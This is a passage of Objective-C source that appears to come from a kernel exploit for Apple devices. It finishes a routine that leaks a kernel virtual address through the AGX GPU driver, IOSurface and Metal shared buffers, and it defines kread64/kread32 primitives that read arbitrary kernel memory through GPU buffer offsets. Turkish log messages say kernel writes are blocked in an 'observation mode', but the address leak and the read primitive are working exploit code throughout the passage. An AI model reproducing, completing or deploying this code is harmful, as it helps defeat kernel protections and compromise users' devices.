            observer_log(@"[W2_VM] regionAddr=0x%llx | size=0x%llx | prot=%d | offsetFromEnd=%lld",
                         (unsigned long long)regionAddr,
                         (unsigned long long)regionSize,
                         (int)regionInfo.protection,
                         (long long)offsetFromEnd);
        } else {
            observer_log(@"[W2_VM] mach_vm_region failed (kr=0x%x)", vmKr);
        }

        uint64_t w2Cand = extract_kva_candidate(w2);
        observer_log(@"[Hypothesis_Test] Var=%s | w2=0x%llx | HypoAddr=0x%llx | w2_cand=0x%llx | w2Inside=%d",
                     var.tag ? var.tag : "unknown",
                     (unsigned long long)w2,
                     (unsigned long long)hypotheticalAddr,
                     (unsigned long long)w2Cand,
                     w2Inside ? 1 : 0);

        if (cand != 0 && foundKva == 0) foundKva = cand;

        id<MTLBuffer> tmpBuf = nil;
        if (ga != 0) {
            tmpBuf = [gDev newBufferWithBytesNoCopy:base
                                             length:alloc
                                            options:MTLResourceStorageModeShared
                                        deallocator:nil];
        }

        if (ga != 0 && tmpBuf && alloc >= sizeof(uint64_t)) {
            uint64_t pattern = 0x4142434445464748ULL;
            memcpy(base, &pattern, sizeof(pattern));

            if (hypoInside) {
                uint64_t scannedKva = scan_window_deltas(tmpBuf, base, alloc, span);
                if (foundKva == 0 && scannedKva != 0) foundKva = scannedKva;
                uint64_t bndKva = scan_boundary_neighbors(tmpBuf, base, alloc, span);
                if (foundKva == 0 && bndKva != 0) foundKva = bndKva;
            } else {
                observer_log(@"[Hypothesis_Test] Skip Scan: HypoAddr 0x%llx is OUTSIDE alloc bounds.",
                             (unsigned long long)hypotheticalAddr);
            }
        }

        if (gSurf) CFRelease(gSurf);
        if (gAgxConn) IOServiceClose(gAgxConn);
        gSurf = s;
        gF1Sid = sid;
        gF1Buf = tmpBuf;
        gAgxConn = ac;
        gRawGpuVa = ga;
        gAgxSpan = span;

        if (verify_kernel_va_range(foundKva)) {
            gKernelBase = foundKva;
            gAgxVa = foundKva;
#if OBSERVER_SURFACE_AUDIT_ENABLED
            run_injected_surface_audit_and_report();
#endif
            return KRW_SUCCESS;
        }
    }

    if (recordCount > 0) {
        observer_log(@"[Diagnostic] No KVA Leak Found. Candidate Summary:");
        for (int i = 0; i < recordCount; i++) {
            observer_log(@"  [%d] Variant: %s | ga: 0x%llx | span: 0x%llx | cand: 0x%llx | gaValid: %d",
                         i + 1,
                         records[i].variantName ? records[i].variantName : "unknown",
                         (unsigned long long)records[i].ga,
                         (unsigned long long)records[i].span,
                         (unsigned long long)records[i].candidateAddr,
                         records[i].gaValid ? 1 : 0);
        }
    }

#if OBSERVER_SURFACE_AUDIT_ENABLED
    run_injected_surface_audit_and_report();
#endif
    if (gSurf) { CFRelease(gSurf); gSurf = NULL; }
    if (gAgxConn) { IOServiceClose(gAgxConn); gAgxConn = 0; }
    return KRW_ERR_NO_KVA_LEAK;
}

uint64_t kread64(uint64_t kaddr) {
    if (gCustomProvider != NULL && gCustomProvider->kread64 != NULL) {
        if (!pp_validate_kernel_address(kaddr)) return 0;
        if (!pp_acquire_execution_lock()) return 0;
        uint64_t val = gCustomProvider->kread64(kaddr);
        pp_release_execution_lock();
        return val;
    }

    if (!gF1Buf || !gRd64Pso || !gQueue || gAgxVa == 0) {
        observer_log(@"kread64: GPU/KVA tabani hazir degil (gAgxVa=0x%llx), 0 donuyor.",
                     (unsigned long long)gAgxVa);
        return 0;
    }
    if (!pp_validate_kernel_address(kaddr)) return 0;
    if (!pp_acquire_execution_lock()) return 0;

    int64_t delta = (int64_t)(kaddr - gAgxVa);
    bool ok = false;
    uint64_t value = raw_gpu_read64_on_buf(gF1Buf, delta, &ok);

    pp_release_execution_lock();
    return ok ? value : 0;
}

bool kwrite64(uint64_t kaddr, uint64_t value) {
    (void)kaddr; (void)value;
    observer_log(@"Gozlem modunda kwrite64 engellendi.");
    return false;
}

uint32_t kread32(uint64_t kaddr) {
    uint64_t aligned = kaddr & ~0x7ULL;
    uint64_t val64 = kread64(aligned);
    return (kaddr & 0x4ULL) ? (uint32_t)(val64 >> 32) : (uint32_t)(val64 & 0xFFFFFFFFULL);
}

bool kwrite32(uint64_t kaddr, uint32_t value) {
    (void)kaddr; (void)value;
    observer_log(@"Gozlem modunda kwrite32 engellendi.");
    return false;
}

void krw_cleanup(void) {
    if (gCustomProvider != NULL && gCustomProvider->cleanup != NULL) {
        gCustomProvider->cleanup();
    }

    if (gSurf) { CFRelease(gSurf); gSurf = NULL; }
    gScratchOutBuf = nil;
    gF1Buf = nil;
    gRd64Pso = nil;
    gQueue = nil;
    gDev = nil;

    if (gAgxConn) { IOServiceClose(gAgxConn); gAgxConn = 0; }
    if (gConn) { IOServiceClose(gConn); gConn = 0; }
    gCtrlSid = 0; gF1Sid = 0;
    gAgxVa = 0; gRawGpuVa = 0; gAgxSpan = 0;
    gKernelBase = 0; gKernelSlide = 0;
    memset(records, 0, sizeof(records));
    recordCount = 0;
}
